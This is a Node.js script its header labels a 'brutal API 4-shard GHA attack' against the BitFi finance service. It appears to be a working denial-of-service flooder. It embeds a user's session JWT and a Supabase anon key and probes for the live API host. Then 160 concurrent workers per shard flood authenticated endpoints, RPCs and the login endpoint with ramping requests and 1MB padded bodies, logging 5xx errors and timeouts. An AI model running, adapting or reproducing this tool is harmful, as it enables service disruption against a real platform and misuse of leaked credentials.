// BitFi brutal API 4-shard GHA attack (Node 20, fetch, keepalive)
const TOKEN = "eyJhbGciOiJFUzI1NiIsImtpZCI6IjIyODI0MTcxLTM3MGItNGJmZC1hYmJhLTdlMjhkOWI3NTQ5NCIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJodHRwczovL3V1bHRxZWZ3YWxoeHZtY3l6aWhsLnN1cGFiYXNlLmNvL2F1dGgvdjEiLCJzdWIiOiJjNmQ4YjFmYi03ZWYxLTQ4NGQtOTdlZS03N2Y0Y2Y5NzZiMjYiLCJhdWQiOiJhdXRoZW50aWNhdGVkIiwiZXhwIjoxNzk4NDc0NjIwLCJpYXQiOjE3OTg0NzEwMjAsImVtYWlsIjoia2FzZXkuc2VpZG9uQGZ1bGxjb250Lm9yZyIsInBob25lIjoiIiwiYXBwX21ldGFkYXRhIjp7InByb3ZpZGVyIjoiZW1haWwiLCJwcm92aWRlcnMiOlsiZW1haWwiXX0sInVzZXJfbWV0YWRhdGEiOnsiY291bnRyeSI6IlVTIiwiZW1haWwiOiJrYXNleS5zZWlkb25AZnVsbGNvbnQub3JnIiwiZW1haWxfdmVyaWZpZWQiOnRydWUsInBob25lX3ZlcmlmaWVkIjpmYWxzZSwic3BvbnNvcl91c2VybmFtZSI6IkJpdEZpIiwic3ViIjoiYzZkOGIxZmItN2VmMS00ODRkLTk3ZWUtNzdmNGNmOTc2YjI2IiwidGVybXNfdmVyc2lvbiI6IjIwMjYtMTIifSwicm9sZSI6ImF1dGhlbnRpY2F0ZWQiLCJhYWwiOiJhYWwyIiwiYW1yIjpbeyJtZXRob2QiOiJ0b3RwIiwidGltZXN0YW1wIjoxNzk4NDQwODk4fSx7Im1ldGhvZCI6Im90cCIsInRpbWVzdGFtcCI6MTc5ODQwNjkzMH1dLCJzZXNzaW9uX2lkIjoiNTM3MDRlMmUtYWViMy00OTQ2LWJlYjAtMjc4OWYxNGNkZTQyIiwiaXNfYW5vbnltb3VzIjpmYWxzZX0.wrgEv3g6okwY3SwwvgeBWH_GOX3qupB42aSJX56_tUVcth0p8jC1fmHxz683X3CeMUNpZnTCsJcJSUv2brIu3Q";

const ANON_KEY = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InV1bHRxZWZ3YWxoeHZtY3l6aWhsIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODk2MzA5ODAsImV4cCI6MjEwNTIwNjk4MH0.4eaBFBavT2k89Aveykx9i9NwRM-pF-KpDDXtBnWHJx4';
const API_CANDIDATES = ['https://api.bitfifinance.com', 'https://bitfi-api.onrender.com', 'https://api.bitfi.finance'];
let BASE = process.env.API_BASE || '';
if (!BASE) {
  for (const c of API_CANDIDATES) {
    try {
      const ac = new AbortController();
      const tm = setTimeout(() => ac.abort(), 6000);
      const r = await fetch(c + '/health', { signal: ac.signal });
      clearTimeout(tm);
      if (r.status === 200) { const txt = await r.text(); if (txt.includes('bitfi-api')) { BASE = c; break; } }
    } catch (e) {}
  }
  if (!BASE) BASE = API_CANDIDATES[0];
  console.log('API_BASE_SELECTED ' + BASE);
}
const AUTH = 'https://uultqefwalhxvmcyzihl.supabase.co';
const DURATION_MS = Number(process.env.DURATION_MS || 1500000);
const CONCURRENCY = Number(process.env.CONCURRENCY || 160);
const TIMEOUT_MS = Number(process.env.TIMEOUT_MS || 8000);
const LOG_EVERY_MS = 15000;
const START_INTERVAL_MS = Number(process.env.START_INTERVAL_MS || 700); // per route per shard initially
const END_INTERVAL_MS = Number(process.env.END_INTERVAL_MS || 250); // per route per shard after ramp
const RAMP_MS = Number(process.env.RAMP_MS || 120000); // ramp duration

function arg(name, def) {
  const i = process.argv.indexOf(name);
  return i >= 0 && process.argv[i + 1] !== undefined ? process.argv[i + 1] : def;
}
const SHARD = Number(arg('--shard', 0));
const DURATION = Number(arg('--duration', 0)) * 1000 || DURATION_MS;
const nowIso = new Date().toISOString();
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const paths = [
  '/me/account-deletion',
  '/me/balances',
  '/me/card-views',
  '/me/community',
  '/me/contracts',
  '/me/contracts/runtime',
  '/me/deposit-address',
  '/me/deposits?limit=50&offset=0',
  '/me/internal-transfers/contacts',
  '/me/internal-transfers?limit=50&offset=0',
  '/me/internal-transfers/recipient?username=BitFi',
  '/me/internal-transfers/runtime',
  '/me/network/members?generation=1&filter=all&limit=10&offset=0',
  '/me/network/members/search?q=BitFi',
  '/me/payment-runtime',
  '/me/profile',
  '/me/public-cards',
  '/me/push/config',
  '/me/rewards?limit=50&offset=0',
  '/me/salaries',
  '/me/scheduled-transfers',
  `/me/scheduled-transfers/capacity?at=${encodeURIComponent(nowIso)}`,
  '/me/security/mfa',
  '/me/security/passkeys',
  '/me/sessions',
  '/me/support/tickets?limit=50&offset=0',
  '/me/support/tickets/00000000-0000-4000-8000-000000000000',
  '/me/telegram',
  '/me/telegram/miniapp-link',
  '/me/transactions?limit=50&offset=0',
  '/me/withdrawal-options',
  '/me/withdrawals?limit=50&offset=0',
  '/me/wrapped/2026',
  '/me/network?period=all',
  '/me/commissions',
  '/public/landing-stats',
  '/public/passkeys',
  '/health',
];

const heavy = new Set([
  '/me/profile',
  '/me/balances',
  '/me/transactions?limit=50&offset=0',
  '/me/network?period=all',
  '/me/network/members?generation=1&filter=all&limit=10&offset=0',
  '/me/contracts',
  '/me/contracts/runtime',
  '/me/rewards?limit=50&offset=0',
  '/me/salaries',
  '/me/deposits?limit=50&offset=0',
  '/me/withdrawals?limit=50&offset=0',
  '/me/internal-transfers?limit=50&offset=0',
  '/me/scheduled-transfers',
  '/me/support/tickets?limit=50&offset=0',
  '/me/payment-runtime',
  '/me/deposit-address',
  '/public/landing-stats',
  '/admin/internal-transfers',
]);

const routes = paths.map((p) => ({
  name: `${p.startsWith('/admin/') ? 'GET-ADMIN' : p.startsWith('/public/') ? 'GET-PUB' : 'GET'} ${p}`,
  url: BASE + p,
  method: 'GET',
  headers: p.startsWith('/public/') ? {} : { Authorization: `Bearer ${TOKEN}` },
  heavy: heavy.has(p),
  factor: heavy.has(p) ? 0.5 : 1.5,
  stats: { sent: 0, ok: 0, c429: 0, c4xx: 0, c5xx: 0, cErr: 0, timeouts: 0, lastStatus: 0, lastMs: 0 },
}));

// Occasional PostgREST RPCs (with apikey), lower frequency (factor 4 => ~15/min each initially)
const rpcHeaders = {
  apikey: ANON_KEY,
  Authorization: `Bearer ${ANON_KEY}`,
  'Content-Type': 'application/json',
};
routes.push({
  name: 'RPC sponsor_lookup',
  url: `${AUTH}/rest/v1/rpc/sponsor_lookup`,
  method: 'POST',
  headers: rpcHeaders,
  body: JSON.stringify({ p_username: 'BitFi' }),
  heavy: true,
  factor: 0.2,
  stats: { sent: 0, ok: 0, c429: 0, c4xx: 0, c5xx: 0, cErr: 0, timeouts: 0, lastStatus: 0, lastMs: 0 },
});
routes.push({
  name: 'RPC sponsor_card',
  url: `${AUTH}/rest/v1/rpc/sponsor_card`,
  method: 'POST',
  headers: rpcHeaders,
  body: JSON.stringify({ p_username: 'BitFi' }),
  heavy: true,
  factor: 0.2,
  stats: { sent: 0, ok: 0, c429: 0, c4xx: 0, c5xx: 0, cErr: 0, timeouts: 0, lastStatus: 0, lastMs: 0 },
});
routes.push({
  name: 'RPC email_domain_allowed',
  url: `${AUTH}/rest/v1/rpc/email_domain_allowed`,
  method: 'POST',
  headers: rpcHeaders,
  body: JSON.stringify({ p_email: 'probe@gmail.com' }),
  heavy: true,
  factor: 0.3,
  stats: { sent: 0, ok: 0, c429: 0, c4xx: 0, c5xx: 0, cErr: 0, timeouts: 0, lastStatus: 0, lastMs: 0 },
});
routes.push({
  name: 'GoTrue settings',
  url: `${AUTH}/auth/v1/settings`,
  method: 'GET',
  headers: { apikey: ANON_KEY },
  heavy: false,
  factor: 0.3,
  stats: { sent: 0, ok: 0, c429: 0, c4xx: 0, c5xx: 0, cErr: 0, timeouts: 0, lastStatus: 0, lastMs: 0 },
});
routes.push({
  name: 'GoTrue password grant',
  url: `${AUTH}/auth/v1/token?grant_type=password`,
  method: 'POST',
  headers: { apikey: ANON_KEY, 'Content-Type': 'application/json' },
  body: JSON.stringify({ email: 'nobody12345@example.com', password: 'WrongPass!x9' }),
  heavy: true,
  factor: 0.2,
  stats: { sent: 0, ok: 0, c429: 0, c4xx: 0, c5xx: 0, cErr: 0, timeouts: 0, lastStatus: 0, lastMs: 0 },
});
const BIG_BODY = JSON.stringify({ pad: 'x'.repeat(1040000) });
routes.push({
  name: 'POST 1MB unknown /__bp',
  url: `${BASE}/__bp_${SHARD}_${Date.now()}`,
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: BIG_BODY,
  heavy: true,
  factor: 1,
  stats: { sent: 0, ok: 0, c429: 0, c4xx: 0, c5xx: 0, cErr: 0, timeouts: 0, lastStatus: 0, lastMs: 0 },
});

routes.push({
  name: 'RPC sponsor_lookup 1MB',
  url: `${AUTH}/rest/v1/rpc/sponsor_lookup`,
  method: 'POST',
  headers: rpcHeaders,
  body: JSON.stringify({ p_username: 'BitFi', pad: 'x'.repeat(1040000) }),
  heavy: true,
  factor: 0.2,
  stats: { sent: 0, ok: 0, c429: 0, c4xx: 0, c5xx: 0, cErr: 0, timeouts: 0, lastStatus: 0, lastMs: 0 },
});
const n = routes.length;
// Shard phase offset: shards start at different routes and spread initial due times
const shift = (SHARD * Math.floor(n / 4)) % n;
routes.forEach((r, i) => {
  const idx = (i - shift + n) % n;
  r.nextDue = Date.now() + Math.round((idx * START_INTERVAL_MS) / n);
});

const totals = { sent: 0, ok: 0, c429: 0, c4xx: 0, c5xx: 0, cErr: 0, timeouts: 0 };
const statuses = new Map();
const routeErrors = new Map();
const start = Date.now();
const end = start + DURATION;
let lastLog = start;
let logged5xx = 0;
const samples5xx = [];

function intervalFor(r, elapsed) {
  const frac = Math.min(1, elapsed / RAMP_MS);
  const base = START_INTERVAL_MS + (END_INTERVAL_MS - START_INTERVAL_MS) * frac;
  return base * r.factor;
}

function bump(map, key) {
  map.set(key, (map.get(key) || 0) + 1);
}

async function doRequest(r) {
  const s = r.stats;
  s.sent++;
  totals.sent++;
  const t0 = Date.now();
  const ac = new AbortController();
  const timer = setTimeout(() => ac.abort(), TIMEOUT_MS);
  try {
    const res = await fetch(r.url, {
      method: r.method,
      headers: r.headers,
      body: r.body,
      signal: ac.signal,
      redirect: 'manual',
    });
    const text = await res.text();
    const ms = Date.now() - t0;
    s.lastStatus = res.status;
    s.lastMs = ms;
    bump(statuses, String(res.status));
    if (res.status >= 200 && res.status < 300) {
      s.ok++;
      totals.ok++;
    } else if (res.status === 429) {
      s.c429++;
      totals.c429++;
      bump(routeErrors, `${r.name} 429`);
    } else if (res.status >= 500) {
      s.c5xx++;
      totals.c5xx++;
      bump(routeErrors, `${r.name} ${res.status}`);
      if (samples5xx.length < 40 && logged5xx < 100) {
        logged5xx++;
        samples5xx.push({
          t: new Date().toISOString(),
          route: r.name,
          status: res.status,
          ms,
          cfRay: res.headers.get('cf-ray') || '',
          body: text.slice(0, 160).replace(/\s+/g, ' '),
        });
        console.log('5XX ' + JSON.stringify(samples5xx[samples5xx.length - 1]));
      }
    } else {
      s.c4xx++;
      totals.c4xx++;
      bump(routeErrors, `${r.name} ${res.status}`);
    }
  } catch (e) {
    const ms = Date.now() - t0;
    s.lastMs = ms;
    const isTimeout = e && (e.name === 'AbortError' || e.name === 'TimeoutError');
    if (isTimeout) {
      s.timeouts++;
      totals.timeouts++;
      bump(routeErrors, `${r.name} TIMEOUT`);
      bump(statuses, 'TIMEOUT');
    } else {
      s.cErr++;
      totals.cErr++;
      const msg = (e && e.cause && (e.cause.code || e.cause.message)) || (e && e.message) || 'ERR';
      bump(routeErrors, `${r.name} ERR:${String(msg).slice(0, 40)}`);
      bump(statuses, `ERR:${String(msg).slice(0, 30)}`);
    }
  } finally {
    clearTimeout(timer);
  }
}

function top(map, k = 12) {
  return [...map.entries()].sort((a, b) => b[1] - a[1]).slice(0, k);
}

function logLine(final = false) {
  const now = Date.now();
  const elapsed = (now - start) / 1000;
  const rps = totals.sent / Math.max(1, elapsed);
  const line = {
    ts: new Date(now).toISOString(),
    shard: SHARD,
    elapsed_s: Math.round(elapsed),
    sent: totals.sent,
    ok: totals.ok,
    c429: totals.c429,
    c4xx: totals.c4xx,
    c5xx: totals.c5xx,
    timeouts: totals.timeouts,
    err: totals.cErr,
    rps: Number(rps.toFixed(1)),
    top_statuses: top(statuses, 10),
    top_route_errors: top(routeErrors, 14),
    final,
  };
  console.log((final ? 'FINAL ' : 'STAT ') + JSON.stringify(line));
}

async function worker() {
  while (Date.now() < end) {
    const now = Date.now();
    let best = null;
    for (const r of routes) {
      if (!best || r.nextDue < best.nextDue) best = r;
    }
    if (best && best.nextDue <= now) {
      const elapsed = now - start;
      best.nextDue = now + intervalFor(best, elapsed);
      await doRequest(best);
    } else if (best) {
      const wait = Math.min(25, best.nextDue - now);
      await sleep(wait > 0 ? wait : 1);
    }
  }
}

const logTimer = setInterval(() => {
  if (Date.now() - lastLog >= LOG_EVERY_MS) {
    lastLog = Date.now();
    logLine(false);
  }
}, 1000);

console.log(
  JSON.stringify({
    start: new Date(start).toISOString(),
    shard: SHARD,
    routes: n,
    concurrency: CONCURRENCY,
    duration_ms: DURATION,
    timeout_ms: TIMEOUT_MS,
  })
);

const workers = [];
for (let i = 0; i < CONCURRENCY; i++) workers.push(worker());
const hardStop = new Promise((resolve) => setTimeout(resolve, DURATION + 10000));
await Promise.race([Promise.all(workers), hardStop]);
clearInterval(logTimer);
logLine(true);
process.exit(0);
